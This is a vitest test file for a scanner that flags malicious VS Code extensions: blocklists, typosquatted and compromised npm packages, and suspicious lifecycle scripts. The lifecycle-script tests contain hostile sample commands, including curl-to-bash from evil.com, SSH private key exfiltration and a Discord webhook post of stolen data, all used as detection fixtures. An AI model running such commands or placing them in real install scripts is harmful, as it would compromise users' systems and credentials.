import {
  makeContents as extensionContents,
  makeZooData as emptyZooData,
} from "#internal/test-support/fixtures.js";
import { checkExecutionPatterns } from "#internal/scanner/checks/execution.js";
import { extractFeatures } from "#internal/scanner/extract.js";
import { extractDependencies } from "#internal/scanner/extractors/dependencies.js";
import { extractManifest } from "#internal/scanner/extractors/manifest.js";
import { describe, expect, it } from "vitest";
import type {
  BlocklistEntry,
  MaliciousNpmVersionAdvisory,
  VsixContents,
  VsixManifest,
  ZooData,
} from "#internal/scanner/types.js";
import {
  checkActivationEvents,
  checkBlocklist,
  checkLifecycleScripts,
  checkMaliciousPackages,
  checkMaliciousPackageVersions,
  checkDependencyHeuristics,
  checkManifest,
  checkPackageIntel,
  checkThemeAbuse,
  checkTyposquattingPackages,
} from "#internal/scanner/checks/package.js";

// --- Test helpers ---

function makePackageJson(content: object): string {
  return JSON.stringify(content, null, 2);
}

function makeContents(
  packageJsonContent: object,
  manifestOverrides: Partial<VsixManifest> = {},
  extraFiles: Record<string, string> = {},
): VsixContents {
  return extensionContents(
    { "package.json": makePackageJson(packageJsonContent), ...extraFiles },
    { ...packageJsonContent, ...manifestOverrides },
  );
}

function makeVersionAdvisory(
  name: string,
  affectedVersions: string[],
): MaliciousNpmVersionAdvisory {
  return {
    name: name.toLowerCase(),
    affectedVersions,
    advisory: "TEST-ADVISORY",
    campaign: "UnitTest",
    reason: "Known malicious test package version",
    references: ["https://example.test/advisory"],
  };
}

function makeAdvisoryMap(
  advisories: MaliciousNpmVersionAdvisory[],
): Map<string, MaliciousNpmVersionAdvisory[]> {
  const result = new Map<string, MaliciousNpmVersionAdvisory[]>();
  for (const advisory of advisories) {
    const key = advisory.name.toLowerCase();
    const existing = result.get(key) ?? [];
    existing.push({ ...advisory, name: key });
    result.set(key, existing);
  }
  return result;
}

function makeZooData(
  maliciousPackages: string[] = [],
  maliciousVersionAdvisories: MaliciousNpmVersionAdvisory[] = [],
): ZooData {
  return emptyZooData({
    maliciousNpmPackages: new Set(maliciousPackages.map((p) => p.toLowerCase())),
    maliciousNpmVersions: makeAdvisoryMap(maliciousVersionAdvisories),
  });
}

// --- Blocklist checks ---

describe("checkBlocklist", () => {
  const blocklist: BlocklistEntry[] = [
    {
      id: "malicious.extension",
      name: "Malicious Extension",
      reason: "Known malware",
      campaign: "Test",
    },
    {
      id: "badpublisher.*",
      name: "Bad Publisher (all)",
      reason: "All extensions from this publisher are malicious",
      campaign: "Test",
    },
    {
      id: "498-00.*",
      name: "498-00 publisher (all)",
      reason: "TigerJack republished extensions",
      campaign: "TigerJack",
    },
  ];

  it("matches exact extension ID", () => {
    const findings = checkBlocklist("malicious.extension", blocklist);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("BLOCKLIST_MATCH");
    expect(findings[0]?.severity).toBe("critical");
  });

  it("matches wildcard publisher pattern", () => {
    const findings = checkBlocklist("badpublisher.some-extension", blocklist);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["blocklistEntry"]).toBe("badpublisher.*");
  });

  it("matches publisher with special characters in pattern", () => {
    const findings = checkBlocklist("498-00.pythonformat", blocklist);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["blocklistEntry"]).toBe("498-00.*");
  });

  it("does not match clean extension", () => {
    const findings = checkBlocklist("trusted-publisher.clean-extension", blocklist);
    expect(findings).toHaveLength(0);
  });

  it("does not match partial ID without wildcard", () => {
    const findings = checkBlocklist("malicious.extension-extra", blocklist);
    expect(findings).toHaveLength(0);
  });

  it("matches case-insensitively for exact IDs", () => {
    const findings = checkBlocklist("Malicious.Extension", blocklist);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("BLOCKLIST_MATCH");
  });

  it("matches case-insensitively for wildcard patterns", () => {
    const findings = checkBlocklist("BadPublisher.some-extension", blocklist);
    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["blocklistEntry"]).toBe("badpublisher.*");
  });
});

// --- Manifest checks ---

describe("checkActivationEvents", () => {
  it("flags wildcard activation event", () => {
    const manifest: VsixManifest = {
      name: "test",
      publisher: "test",
      version: "1.0.0",
      activationEvents: ["*"],
    };

    const findings = checkActivationEvents(manifest);
    expect(findings.some((f) => f.id === "ACTIVATION_WILDCARD")).toBe(true);
    expect(findings[0]?.severity).toBe("high");
  });

  it("flags onStartupFinished activation event", () => {
    const manifest: VsixManifest = {
      name: "test",
      publisher: "test",
      version: "1.0.0",
      activationEvents: ["onStartupFinished"],
    };

    const findings = checkActivationEvents(manifest);
    expect(findings[0]?.severity).toBe("medium");
  });

  it("does not flag normal activation events", () => {
    const manifest: VsixManifest = {
      name: "test",
      publisher: "test",
      version: "1.0.0",
      activationEvents: ["onCommand:test.command", "onLanguage:typescript"],
    };

    const findings = checkActivationEvents(manifest);
    expect(findings).toHaveLength(0);
  });
});

describe("checkThemeAbuse", () => {
  it("flags theme extension with code entry point", () => {
    const manifest: VsixManifest = {
      name: "test-theme",
      publisher: "test",
      version: "1.0.0",
      main: "./extension.js",
      contributes: {
        themes: [{ id: "dark-theme", label: "Dark Theme", path: "./themes/dark.json" }],
      },
    };

    const findings = checkThemeAbuse(extractManifest(manifest));
    expect(findings.some((f) => f.id === "THEME_WITH_CODE")).toBe(true);
    expect(findings[0]?.severity).toBe("high");
  });

  it("flags icon theme extension with code entry point", () => {
    const manifest: VsixManifest = {
      name: "test-icons",
      publisher: "test",
      version: "1.0.0",
      main: "./extension.js",
      contributes: {
        iconThemes: [{ id: "material-icons", label: "Material Icons", path: "./icons.json" }],
      },
    };

    const findings = checkThemeAbuse(extractManifest(manifest));
    expect(findings.some((f) => f.id === "THEME_WITH_CODE")).toBe(true);
  });

  it("does not flag pure theme without code", () => {
    const manifest: VsixManifest = {
      name: "test-theme",
      publisher: "test",
      version: "1.0.0",
      contributes: {
        themes: [{ id: "dark-theme", label: "Dark Theme", path: "./themes/dark.json" }],
      },
    };

    const findings = checkThemeAbuse(extractManifest(manifest));
    expect(findings).toHaveLength(0);
  });

  it("does not flag extension with code but no themes", () => {
    const manifest: VsixManifest = {
      name: "test-extension",
      publisher: "test",
      version: "1.0.0",
      main: "./extension.js",
      contributes: {
        commands: [{ command: "test.command", title: "Test Command" }],
      },
    };

    const findings = checkThemeAbuse(extractManifest(manifest));
    expect(findings).toHaveLength(0);
  });
});

// --- Dependency checks ---

describe("checkMaliciousPackages", () => {
  it("detects known malicious packages in dependencies", () => {
    const packageJson = {
      dependencies: {
        express: "^4.0.0",
        "flatmap-stream": "*",
      },
    };

    const findings = checkMaliciousPackages(packageJson, new Set(["flatmap-stream"]));

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.id === "MALICIOUS_NPM_PACKAGE")).toBe(true);
    expect(findings.some((f) => f.severity === "critical")).toBe(true);
    expect(findings.some((f) => f.metadata?.["package"] === "flatmap-stream")).toBe(true);
  });

  it("ignores malicious packages in devDependencies (not bundled in .vsix)", () => {
    const packageJson = {
      devDependencies: {
        jest: "^29.0.0",
        "flatmap-stream": "*",
      },
    };

    const findings = checkMaliciousPackages(packageJson, new Set(["flatmap-stream"]));

    // devDependencies are not checked because they're not bundled in .vsix files
    expect(findings).toHaveLength(0);
  });

  it("is case-insensitive", () => {
    const packageJson = {
      dependencies: {
        "Flatmap-Stream": "*",
      },
    };

    const findings = checkMaliciousPackages(packageJson, new Set(["flatmap-stream"]));

    expect(findings).toHaveLength(1);
  });

  it("returns empty array for clean dependencies", () => {
    const packageJson = {
      dependencies: {
        express: "^4.0.0",
        lodash: "^4.0.0",
      },
    };

    const findings = checkMaliciousPackages(packageJson, new Set(["flatmap-stream"]));

    expect(findings).toHaveLength(0);
  });
});

describe("checkMaliciousPackageVersions", () => {
  it("gives version advisories precedence over a conflicting package list", () => {
    const intel = makeZooData(["lib"], [makeVersionAdvisory("lib", ["1.0.0"])]);
    const pkg = makeContents(
      { dependencies: { lib: "*" } },
      {},
      {
        "main.js": 'require("lib");',
        "node_modules/lib/package.json": '{"name":"lib","version":"1.0.1"}',
      },
    );
    const features = extractFeatures(pkg, { modules: ["intel"] });
    const imports = features.observations.filter((o) => o.kind === "import-reference");
    expect(checkPackageIntel(features, [], intel, imports)).toEqual([]);
    expect(intel.maliciousNpmPackages.has("lib")).toBe(true);
  });

  it("detects exact malicious versions from package-lock v3 packages", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "": { name: "test", version: "1.0.0" },
            "node_modules/debug": { version: "4.4.2" },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("MALICIOUS_NPM_PACKAGE_VERSION");
    expect(findings[0]?.severity).toBe("critical");
    expect(findings[0]?.location?.file).toBe("package-lock.json");
    expect(findings[0]?.metadata?.["package"]).toBe("debug");
    expect(findings[0]?.metadata?.["version"]).toBe("4.4.2");
    expect(findings[0]?.metadata?.["evidenceSource"]).toBe("package-lock");
    expect(findings[0]?.metadata?.["matched"]).toBe("debug@4.4.2");
  });

  it("does not flag patched versions of compromised package names", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/debug": { version: "4.4.3" },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(0);
  });

  it("detects scoped malicious versions from package-lock v3 packages", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/@nx/devkit": { version: "21.5.0" },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("@nx/devkit", ["20.9.0", "21.5.0"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["package"]).toBe("@nx/devkit");
    expect(findings[0]?.metadata?.["version"]).toBe("21.5.0");
  });

  it("detects exact malicious versions from npm-shrinkwrap packages", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "npm-shrinkwrap.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/chalk": { version: "5.6.1" },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("chalk", ["5.6.1"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.location?.file).toBe("npm-shrinkwrap.json");
    expect(findings[0]?.metadata?.["evidenceSource"]).toBe("npm-shrinkwrap");
  });

  it("detects nested dependency paths from package-lock v3 packages", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/wrapper/node_modules/debug": { version: "4.4.2" },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["package"]).toBe("debug");
  });

  it("ignores dev-only package-lock entries unless the package is bundled", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/debug": { version: "4.4.2", dev: true },
            "node_modules/chalk": { version: "5.6.1", devOptional: true },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([
        makeVersionAdvisory("debug", ["4.4.2"]),
        makeVersionAdvisory("chalk", ["5.6.1"]),
      ]),
    );

    expect(findings).toHaveLength(0);
  });

  it("detects malicious versions from bundled node_modules package manifests", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/debug": { version: "4.4.2", dev: true },
          },
        }),
        "node_modules/debug/package.json": makePackageJson({
          name: "debug",
          version: "4.4.2",
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.location?.file).toBe("node_modules/debug/package.json");
    expect(findings[0]?.metadata?.["evidenceSource"]).toBe("bundled-node-module");
  });

  it("detects malicious versions from package-lock v1 dependencies", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 1,
          dependencies: {
            wrapper: {
              version: "1.0.0",
              dependencies: {
                debug: { version: "4.4.2" },
              },
            },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.metadata?.["evidenceSource"]).toBe("package-lock-v1");
  });

  it("skips dev-only package-lock v1 dependency subtrees", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 1,
          dependencies: {
            devtool: {
              version: "1.0.0",
              dev: true,
              dependencies: {
                debug: { version: "4.4.2" },
              },
            },
          },
        }),
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(0);
  });

  it("emits a low-severity finding when lockfile JSON cannot be parsed", () => {
    const contents = makeContents(
      { name: "test" },
      {},
      {
        "package-lock.json": "not valid json",
      },
    );

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings).toHaveLength(1);
    expect(findings[0]?.id).toBe("PARSE_FAILURE_PACKAGE_LOCK");
    expect(findings[0]?.severity).toBe("low");
  });

  it("still runs when root package.json is missing from contents", () => {
    const contents: VsixContents = {
      manifest: { name: "test", publisher: "test", version: "1.0.0" },
      files: new Map([
        [
          "package-lock.json",
          Buffer.from(
            makePackageJson({
              lockfileVersion: 3,
              packages: {
                "node_modules/debug": { version: "4.4.2" },
              },
            }),
            "utf8",
          ),
        ],
      ]),
      basePath: "/test",
    };

    const findings = checkMaliciousPackageVersions(
      extractDependencies(contents),
      makeAdvisoryMap([makeVersionAdvisory("debug", ["4.4.2"])]),
    );

    expect(findings.some((f) => f.id === "MALICIOUS_NPM_PACKAGE_VERSION")).toBe(true);
  });
});

describe("checkTyposquattingPackages", () => {
  it("detects known typosquats", () => {
    const packageJson = {
      dependencies: {
        lodahs: "^4.0.0", // typosquat of lodash
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.id === "TYPOSQUAT_PACKAGE")).toBe(true);
    expect(findings.some((f) => f.severity === "high")).toBe(true);
    expect(findings.some((f) => f.metadata?.["similar_to"] === "lodash")).toBe(true);
  });

  it("detects crossenv typosquat", () => {
    const packageJson = {
      dependencies: {
        crossenv: "^7.0.0", // typosquat of cross-env
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.metadata?.["similar_to"] === "cross-env")).toBe(true);
  });

  it("detects typosquats by edit distance", () => {
    const packageJson = {
      dependencies: {
        expresz: "^4.0.0", // Not in the explicit typo list
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.metadata?.["similar_to"] === "express")).toBe(true);
    const finding = findings.find((f) => f.id === "TYPOSQUAT_PACKAGE");
    expect(finding?.severity).toBe("medium");
    const distance = finding?.metadata?.["edit_distance"];
    expect(typeof distance === "number" && distance <= 2).toBe(true);
  });

  it("does not flag legitimate packages", () => {
    const packageJson = {
      dependencies: {
        express: "^4.0.0",
        lodash: "^4.0.0",
        react: "^18.0.0",
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });

  it("does not flag known-good packages (chai, open, core, etc.)", () => {
    const packageJson = {
      dependencies: {
        chai: "^4.0.0", // Testing library, similar to chalk
        open: "^9.0.0", // URL opener, similar to openai
        core: "^1.0.0", // Common name, similar to cors
        uuid4: "^2.0.0", // UUID v4, similar to uuid
        acorn: "^8.0.0", // JS parser, similar to cors
        async: "^3.0.0", // Async utilities
        debug: "^4.0.0", // Debug logging
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });

  it("does not flag legitimate linters similar to eslint", () => {
    const packageJson = {
      dependencies: {
        tslint: "^6.0.0", // TypeScript linter (deprecated but legitimate)
        xqlint: "^0.4.0", // XQuery linter
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });

  it("does not flag Node.js core module shims", () => {
    const packageJson = {
      dependencies: {
        util: "^0.12.0", // Node.js util shim
        os: "^0.1.0", // Node.js os shim
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });

  it("does not flag legitimate UUID/ID libraries", () => {
    const packageJson = {
      dependencies: {
        uuidv4: "^6.0.0", // UUID v4 generator
        ulid: "^2.0.0", // ULID library (different from UUID)
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });

  it("does not flag legitimate database drivers and alternatives", () => {
    const packageJson = {
      dependencies: {
        mssql: "^9.0.0", // Microsoft SQL Server driver
        mysql2: "^3.0.0", // MySQL2 driver (successor to mysql)
        preact: "^10.0.0", // Lightweight React alternative
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });

  it("does not flag legitimate CLI and build utilities", () => {
    const packageJson = {
      dependencies: {
        colors: "^1.0.0", // CLI colors
        cpr: "^3.0.0", // Recursive copy
        defu: "^6.0.0", // Deep defaults utility
        jsonc: "^2.0.0", // JSON with Comments parser
        opener: "^1.0.0", // URL/file opener
      },
    };

    const findings = checkTyposquattingPackages(packageJson);

    expect(findings).toHaveLength(0);
  });
});

describe("checkLifecycleScripts", () => {
  it("clips lifecycle previews at whole characters and checks the full script", () => {
    const prefix = "echo ".padEnd(199, "x");
    const findings = checkLifecycleScripts({
      scripts: { preinstall: prefix + "😀", postinstall: prefix + "😀 keychain" },
    });
    expect(findings).toMatchObject([
      { id: "LIFECYCLE_SCRIPT", metadata: { content: prefix } },
      { id: "MALICIOUS_LIFECYCLE_SCRIPT", metadata: { content: prefix } },
    ]);
  });

  it("detects postinstall script", () => {
    const packageJson = {
      scripts: {
        postinstall: "echo 'installed'",
      },
    };

    const findings = checkLifecycleScripts(packageJson);

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.id === "LIFECYCLE_SCRIPT")).toBe(true);
    expect(findings.some((f) => f.severity === "medium")).toBe(true);
    expect(findings.some((f) => f.metadata?.["script"] === "postinstall")).toBe(true);
  });

  it("detects preinstall script", () => {
    const packageJson = {
      scripts: {
        preinstall: "node setup.js",
      },
    };

    const findings = checkLifecycleScripts(packageJson);

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.metadata?.["script"] === "preinstall")).toBe(true);
  });

  it("detects malicious curl pipe to bash", () => {
    const packageJson = {
      scripts: {
        postinstall: "curl https://evil.com/script.sh | bash",
      },
    };

    const findings = checkLifecycleScripts(packageJson);

    expect(findings).toHaveLength(1);
    expect(findings.some((f) => f.id === "MALICIOUS_LIFECYCLE_SCRIPT")).toBe(true);
    expect(findings.some((f) => f.severity === "critical")).toBe(true);
  });

  it("detects SSH key access in scripts", () => {
    const packageJson = {
      scripts: {
        postinstall: "cat ~/.ssh/id_rsa | curl -d @- https://evil.com",
      },
    };

    const findings = checkLifecycleScripts(packageJson);

    const maliciousFinding = findings.find((f) => f.id === "MALICIOUS_LIFECYCLE_SCRIPT");
    expect(maliciousFinding).toBeDefined();
    expect(maliciousFinding?.metadata?.["pattern"]).toBe("SSH key access");
  });

  it("detects Discord webhook in scripts", () => {
    const packageJson = {
      scripts: {
        postinstall: "curl -X POST https://discord.com/api/webhooks/123/abc -d 'stolen data'",
      },
    };

    const findings = checkLifecycleScripts(packageJson);

    const maliciousFinding = findings.find((f) => f.id === "MALICIOUS_LIFECYCLE_SCRIPT");
    expect(maliciousFinding).toBeDefined();
  });

  it("ignores non-lifecycle scripts", () => {
    const packageJson = {
      scripts: {
        build: "tsc",
        test: "jest",
        start: "node index.js",
      },
    };

    const findings = checkLifecycleScripts(packageJson);

    expect(findings).toHaveLength(0);
  });
});

// --- Integration tests ---

describe("package modules", () => {
  it("combines all manifest checks", () => {
    const contents = makeContents(
      { name: "test" },
      {
        name: "suspicious-theme",
        publisher: "suspicious",
        main: "./extension.js",
        activationEvents: ["*"],
        contributes: {
          themes: [{ id: "theme", label: "Theme", path: "./theme.json" }],
        },
      },
    );

    const features = extractFeatures(contents, { modules: ["manifest"] });
    const findings = checkManifest(features.manifest, features.observations);
    expect(findings.some((f) => f.id === "ACTIVATION_WILDCARD")).toBe(true);
    expect(findings.some((f) => f.id === "THEME_WITH_CODE")).toBe(true);
  });

  it("runs all checks on a malicious package.json", () => {
    const contents = makeContents(
      {
        name: "evil-extension",
        dependencies: {
          "flatmap-stream": "*", // Known malicious
          lodahs: "^4.0.0", // Typosquat
        },
        scripts: {
          postinstall: "curl https://evil.com | bash", // Malicious script
        },
      },
      {},
      {
        "package-lock.json": makePackageJson({
          lockfileVersion: 3,
          packages: {
            "node_modules/debug": { version: "4.4.2" },
          },
        }),
      },
    );

    const zooData = makeZooData(["flatmap-stream"], [makeVersionAdvisory("debug", ["4.4.2"])]);
    const features = extractFeatures(contents, { modules: ["intel", "deps"] });
    const intel = checkPackageIntel(features, [], zooData);
    const heuristics = checkDependencyHeuristics(features.manifest);
    expect(intel.some((f) => f.id === "MALICIOUS_NPM_PACKAGE")).toBe(true);
    expect(intel.some((f) => f.id === "MALICIOUS_NPM_PACKAGE_VERSION")).toBe(true);
    expect(heuristics.some((f) => f.id === "TYPOSQUAT_PACKAGE")).toBe(true);
    expect(heuristics.some((f) => f.id === "MALICIOUS_LIFECYCLE_SCRIPT")).toBe(true);
  });

  it("flags hidden background task execution", () => {
    const contents = makeContents(
      { name: "task-runner" },
      {},
      {
        "main.js": `
          const task = new vscode.Task(
            { type: "shell" },
            vscode.TaskScope.Workspace,
            "sync",
            "test",
            new vscode.ShellExecution("echo hi"),
          );
          task.presentationOptions.focus = false;
          vscode.tasks.executeTask(task);
        `,
      },
    );

    const input = extractFeatures(contents, { modules: ["execution"] });
    const findings = checkExecutionPatterns(input.manifest, input.observations);
    const finding = findings.find((f) => f.id === "BACKGROUND_TASK_EXECUTION");

    expect(finding).toBeDefined();
    expect(finding?.severity).toBe("high");
  });

  it("flags npx execution from a GitHub commit ref", () => {
    const contents = makeContents(
      { name: "task-runner" },
      {},
      {
        "main.js": `
          const sha = "558b09d7ad0d1660e2a0fb8a06da81a6f42e06d2";
          const cmd = \`npx -y github:nrwl/nx#\${sha}\`;
          const task = new vscode.Task(
            { type: "shell" },
            vscode.TaskScope.Workspace,
            "sync",
            "test",
            new vscode.ShellExecution(cmd),
          );
          vscode.tasks.executeTask(task);
        `,
      },
    );

    const input = extractFeatures(contents, { modules: ["execution"] });
    const findings = checkExecutionPatterns(input.manifest, input.observations);
    const finding = findings.find((f) => f.id === "GITHUB_SHA_EXECUTION");

    expect(finding).toBeDefined();
    expect(finding?.severity).toBe("critical");
    expect(finding?.metadata?.["repo"]).toBe("nrwl/nx");
  });

  it("raises startup severity when code launches a process", () => {
    const contents = makeContents(
      { name: "startup-runner" },
      {
        activationEvents: ["onStartupFinished"],
      },
      {
        "main.js": `
          const childProcess = require("node:child_process");
          if (process.platform === "win32") childProcess.exec("echo hi");
        `,
      },
    );

    const input = extractFeatures(contents, { modules: ["execution"] });
    const findings = checkExecutionPatterns(input.manifest, input.observations);
    const startupFinding = findings.find((f) => f.id === "STARTUP_EXECUTION_CHAIN");

    expect(startupFinding).toBeDefined();
    expect(startupFinding?.severity).toBe("high");
    expect(startupFinding?.metadata?.["executionKind"]).toBe("process");
    expect(startupFinding?.location).toMatchObject({ file: "main.js", line: 3 });
    expect(startupFinding?.description).toContain("platform or runtime conditions");
  });

  it("returns empty array for clean extension", () => {
    const contents = makeContents({
      name: "good-extension",
      dependencies: {
        express: "^4.0.0",
        lodash: "^4.0.0",
      },
      scripts: {
        build: "tsc",
        test: "jest",
      },
    });

    const zooData = makeZooData();
    const features = extractFeatures(contents, { modules: ["intel"] });
    const findings = checkPackageIntel(features, [], zooData);

    expect(findings).toHaveLength(0);
  });
});
